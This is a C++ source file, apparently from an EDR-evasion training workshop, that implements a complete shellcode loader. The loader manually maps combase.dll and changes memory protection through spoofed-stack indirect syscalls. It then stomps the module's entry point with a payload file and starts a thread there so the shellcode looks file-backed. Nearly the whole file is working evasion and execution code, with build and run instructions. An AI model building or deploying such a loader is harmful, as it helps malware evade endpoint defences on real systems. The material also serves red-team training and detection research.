// ===========================================================================
// 3.3  Stack Spoofing + Indirect Syscalls + Module Stomping — full chain
//      EDR Evasion Techniques Workshop — Part 3 (Loader: Stack Spoofing), 3.3
//      Educational / authorized lab use only.
//
// 2.1/2.2 left one signal: the VirtualProtect RW/RX flip on a system32 DLL
// (image hollowing rule). 3.3 merges everything from the workshop so far:
//   * combase.dll mapped manually as SEC_IMAGE (2.2: no LoadLibrary, DllMain
//     never runs, no PEB entry, pristine entry point)
//   * the protection flips go through Patch() + NtProtectVirtualMemoryStub
//     (3.2) — spoofed stack, no kernelbase, no user-mode hooks
//   * the shellcode runs from the stomped entry point (file-backed; PDF 3.3.3:
//     "shellcode starts from combase.dll")
//
// Result: NtProtectVirtualMemory traces are spoofed AND the payload's origin
// is a legitimate module — both Unbacked indicators gone.
//
// BUILD:  ml64 /c asm\spoof.asm
//         cl /EHsc /W4 3_3_stackspoof_syscall_stomping.cpp spoof.obj /Fe:3_3_stackspoof_syscall_stomping.exe
// RUN:    3_3_stackspoof_syscall_stomping.exe [calc.bin]
// DEBUG (PDF 3.3.3): call stack of NtProtectVirtualMemory -> spoofed (ntdll
//   gadget); call stack of the shellcode thread -> combase.dll.
// ===========================================================================

#include "common.h"

static const wchar_t* kDecoyPath = L"C:\\Windows\\System32\\combase.dll";

int main(int argc, char* argv[]) {
    const char* pszPayloadPath = (argc > 1) ? argv[1] : "calc.bin";

    std::vector<BYTE> payload;
    if (!ReadPayload(pszPayloadPath, payload)) {
        return 1;
    }

    // ---- Step 0: gadgets + SSN sanity check ----
    SPOOF_CONTEXT ctx = {};
    if (!FindGadgets(&ctx) || !ctx.bReady) {
        return 1;
    }
    CheckStubSSNs();

    // ---- Step 1: manual SEC_IMAGE map of combase.dll (same steps as 2.2) ---
    fnNtCreateSection    pNtCreateSection    = ResolveNtApi<fnNtCreateSection>("NtCreateSection");
    fnNtMapViewOfSection pNtMapViewOfSection = ResolveNtApi<fnNtMapViewOfSection>("NtMapViewOfSection");
    fnNtCreateThreadEx   pNtCreateThreadEx   = ResolveNtApi<fnNtCreateThreadEx>("NtCreateThreadEx");
    if (!pNtCreateSection || !pNtMapViewOfSection || !pNtCreateThreadEx) {
        return 1;
    }

    HANDLE hFile = CreateFileW(kDecoyPath, GENERIC_READ, 0, nullptr,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {
        std::cerr << "[-] CreateFileW failed: " << GetLastError() << "\n";
        return 1;
    }
    HANDLE hSection = nullptr;
    NTSTATUS status = pNtCreateSection(&hSection, SECTION_ALL_ACCESS, nullptr,
                                       nullptr, PAGE_READONLY, SEC_IMAGE, hFile);
    CloseHandle(hFile);
    if (!NT_SUCCESS(status) || !hSection) {
        std::cerr << "[-] NtCreateSection failed: 0x" << std::hex << status
                  << std::dec << "\n";
        return 1;
    }
    std::cout << "[+] Section created (SEC_IMAGE)\n";

    PVOID uMappedModule = nullptr;
    SIZE_T sViewSize = 0;
    status = pNtMapViewOfSection(hSection, (HANDLE)-1, &uMappedModule, 0, 0,
                                 nullptr, &sViewSize, ViewShare, 0,
                                 PAGE_EXECUTE_READWRITE);
    if (!NT_SUCCESS(status) || !uMappedModule) {
        std::cerr << "[-] NtMapViewOfSection failed: 0x" << std::hex << status
                  << std::dec << "\n";
        return 1;
    }
    std::cout << "[+] Mapped shadow copy of combase.dll at 0x" << std::hex
              << reinterpret_cast<UINT_PTR>(uMappedModule) << std::dec << "\n";

    // ---- Step 2: parse the mapped PE headers for the entry point ----
    auto pDos = reinterpret_cast<PIMAGE_DOS_HEADER>(uMappedModule);
    auto pNt  = reinterpret_cast<PIMAGE_NT_HEADERS64>(
        reinterpret_cast<PBYTE>(uMappedModule) + pDos->e_lfanew);
    DWORD rvaEntryPoint = pNt->OptionalHeader.AddressOfEntryPoint;
    PVOID uEntryPoint   = reinterpret_cast<PBYTE>(uMappedModule) + rvaEntryPoint;

    PIMAGE_SECTION_HEADER pSection = IMAGE_FIRST_SECTION(pNt);
    PIMAGE_SECTION_HEADER pText = nullptr;
    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; ++i) {
        if (std::strncmp(reinterpret_cast<const char*>(pSection[i].Name),
                         ".text", 5) == 0) {
            pText = &pSection[i];
            break;
        }
    }
    if (!pText || rvaEntryPoint < pText->VirtualAddress ||
        rvaEntryPoint >= pText->VirtualAddress + pText->Misc.VirtualSize) {
        std::cerr << "[-] Entry point not inside .text - aborting\n";
        return 1;
    }
    std::cout << "[+] Entry point at combase+0x" << std::hex << rvaEntryPoint
              << std::dec << " (shadow copy, DllMain never ran)\n";

    // ---- Verify inputs and spoofing context (PDF 3.3.2) ----
    if (!uEntryPoint || payload.empty() || !ctx.bReady) {
        std::cerr << "[-] Invalid inputs or missing spoofing context\n";
        return 1;
    }

    // ---- Step 3: RW flip via spoofed indirect syscall (PDF 3.3.2) ----
    PVOID  pBase           = uEntryPoint;      // in/out: rounded to page base
    SIZE_T sRegionSize     = payload.size();   // in/out: rounded to page size
    DWORD  dwOldProtection = 0;
    std::cout << "[+] NtProtectVirtualMemory (RW) via spoofed indirect syscall\n";
    UINT_PTR uStatus = Patch(reinterpret_cast<PVOID>(NtProtectVirtualMemoryStub), 6,
                             ctx.pGadget,
                             reinterpret_cast<PVOID>(static_cast<UINT_PTR>(-1)),      // hProcess = current
                             reinterpret_cast<PVOID>(&pBase),                         // *BaseAddress
                             reinterpret_cast<PVOID>(&sRegionSize),                   // *RegionSize
                             reinterpret_cast<PVOID>(static_cast<UINT_PTR>(PAGE_READWRITE)),  // NewProtect
                             reinterpret_cast<PVOID>(&dwOldProtection),               // *OldProtect
                             ctx.pSyscallGadget);                                     // extra slot 6
    if (!NT_SUCCESS(static_cast<NTSTATUS>(uStatus))) {
        std::cerr << "[-] NtProtectVirtualMemory(RW) failed: 0x" << std::hex
                  << uStatus << std::dec << "\n";
        return 1;
    }

    // ---- Step 4: stomp the mapped entry point with the payload ----
    memcpy(uEntryPoint, payload.data(), payload.size());
    std::cout << "[+] Stomped " << payload.size() << " bytes over combase+0x"
              << std::hex << rvaEntryPoint << std::dec << "\n";

    // ---- Step 5: restore the original protection (spoofed, PDF 3.3.2) ----
    pBase       = uEntryPoint;        // re-set address and size for the restore call
    sRegionSize = payload.size();
    uStatus = Patch(reinterpret_cast<PVOID>(NtProtectVirtualMemoryStub), 6,
                    ctx.pGadget,
                    reinterpret_cast<PVOID>(static_cast<UINT_PTR>(-1)),      // hProcess
                    reinterpret_cast<PVOID>(&pBase),                         // *BaseAddress
                    reinterpret_cast<PVOID>(&sRegionSize),                   // *RegionSize
                    reinterpret_cast<PVOID>(static_cast<UINT_PTR>(dwOldProtection)),  // NewProtect = original
                    reinterpret_cast<PVOID>(&dwOldProtection),               // *OldProtect (dummy)
                    ctx.pSyscallGadget);                                     // extra slot 6
    if (!NT_SUCCESS(static_cast<NTSTATUS>(uStatus))) {
        std::cerr << "[-] NtProtectVirtualMemory(restore) failed: 0x" << std::hex
                  << uStatus << std::dec << "\n";
        return 1;
    }
    std::cout << "[+] Protection restored (RX)\n";

    // ---- Step 6: execute from the stomped entry point (file-backed) ----
    HANDLE hThread = nullptr;
    status = pNtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, nullptr, (HANDLE)-1,
                               reinterpret_cast<LPTHREAD_START_ROUTINE>(uEntryPoint),
                               nullptr, 0, 0, 0, 0, nullptr);
    if (!NT_SUCCESS(status) || !hThread) {
        std::cerr << "[-] NtCreateThreadEx failed: 0x" << std::hex << status
                  << std::dec << "\n";
        return 1;
    }
    std::cout << "[+] Thread started — shellcode begins inside combase.dll "
              << "(check StartAddress and call stack in System Informer)\n";

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    CloseHandle(hSection);  // the view stays mapped — the payload still lives there

    std::cout << "[+] Done\n";
    return 0;
}
